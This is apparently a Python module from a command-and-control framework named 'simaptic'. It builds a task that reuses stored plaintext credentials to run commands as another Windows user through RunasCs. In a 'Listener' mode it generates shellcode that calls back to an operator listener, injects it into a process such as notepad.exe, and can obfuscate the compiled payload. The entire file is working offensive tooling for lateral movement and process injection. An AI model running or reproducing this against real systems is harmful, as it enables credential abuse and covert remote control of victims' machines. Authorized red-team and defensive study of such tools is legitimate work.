import base64
import json

from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.shellcode_compiler import generate_pic_shellcode
_PROCESS_FUNCTION_MAP = {
    "asuserw": "0",
    "tokenw": "1",
    "logonw": "2",
}


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        main_menu = context.main_menu
        params = dict(context.params)

        # --- Credential resolution (same pattern as runas.py) ---
        cred_id = params.get("CredID", "")
        if cred_id:
            with SessionLocal() as db:
                cred = main_menu.credentialsv2.get_by_id(db, cred_id)
                if not cred:
                    raise ModuleValidationException("CredID is invalid!")
                if cred.credtype != "plaintext":
                    raise ModuleValidationException(
                        "A CredID with a plaintext password must be used!"
                    )
                if cred.domain:
                    params["Domain"] = cred.domain
                if cred.username:
                    params["UserName"] = cred.username
                params["Password"] = cred.password

        domain = params.get("Domain", "")
        username = params.get("UserName", "")
        password = params.get("Password", "")

        if not username:
            raise ModuleValidationException(
                "UserName is required (or supply a CredID)!"
            )
        # Password may be empty (legitimate empty-password accounts)

        # --- Mode: Listener (shellcode inject) or Command (RunasCs) ---
        mode = str(params.get("Mode", "Command"))
        module = context.module
        dot_net_version = params.get("DotNetVersion", "net40").lower()
        obfuscate = context.obfuscate

        if mode == "Listener":
            listener_name = params.get("Listener", "")
            if not listener_name:
                raise ModuleValidationException(
                    "Listener is required when Mode is set to Listener."
                )
            language = str(params.get("Language", "powershell")).lower()
            process_name = params.get("ProcessName", "notepad.exe")

            shellcode = generate_pic_shellcode(
                main_menu, listener_name, language
            )
            sc_b64 = base64.b64encode(shellcode).decode("utf-8")

            # Args: --inject, username, password, domain, processName, shellcode
            inject_args = [
                "--inject", username, password, domain, process_name, sc_b64,
            ]

            script_file = main_menu.dotnet_compiler.compile_task(
                module.compiler_yaml,
                module.name,
                dot_net_version=dot_net_version,
                confuse=obfuscate,
                source_roots=main_menu.modulesv2.csharp_source_roots(module),
                reference_roots=main_menu.modulesv2.csharp_reference_roots(
                    module
                ),
            )

            filtered_params = {
                str(i): base64.b64encode(
                    arg.encode("utf-8") if isinstance(arg, str) else arg
                ).decode("utf-8")
                for i, arg in enumerate(inject_args)
            }
        else:
            # --- Build RunasCs positional args: username password cmd ---
            cmd = params.get("Cmd", "cmd.exe")
            arguments = params.get("Arguments", "")
            if arguments:
                full_cmd = f"{cmd} {arguments}"
            else:
                full_cmd = cmd

            runascs_args = [username, password, full_cmd]

            if domain:
                runascs_args.extend(["-d", domain])

            proc_func = str(params.get("ProcessFunction", "auto")).lower()
            if proc_func != "auto":
                mapped = _PROCESS_FUNCTION_MAP.get(proc_func)
                if mapped is None:
                    raise ModuleValidationException(
                        f"Invalid ProcessFunction '{proc_func}'. "
                        "Use: auto, LogonW, TokenW, or AsUserW."
                    )
                runascs_args.extend(["-f", mapped])

            logon_type = str(params.get("LogonType", "2"))
            if logon_type != "2":
                runascs_args.extend(["-l", logon_type])

            timeout = str(params.get("Timeout", "120000"))
            if timeout != "120000":
                runascs_args.extend(["-t", timeout])

            if str(params.get("ForceProfile", False)).lower() in ("true", "1"):
                runascs_args.append("--force-profile")

            script_file = main_menu.dotnet_compiler.compile_task(
                module.compiler_yaml,
                module.name,
                dot_net_version=dot_net_version,
                confuse=obfuscate,
                source_roots=main_menu.modulesv2.csharp_source_roots(module),
                reference_roots=main_menu.modulesv2.csharp_reference_roots(
                    module
                ),
            )

            filtered_params = {
                str(i): base64.b64encode(
                    arg.encode("utf-8")
                ).decode("utf-8")
                for i, arg in enumerate(runascs_args)
            }

        param_json = json.dumps(filtered_params)
        base64_json = base64.b64encode(
            param_json.encode("utf-8")
        ).decode("utf-8")

        return ModuleResult(
            data=f"{script_file}|,{base64_json}",
            files=[script_file],
        )
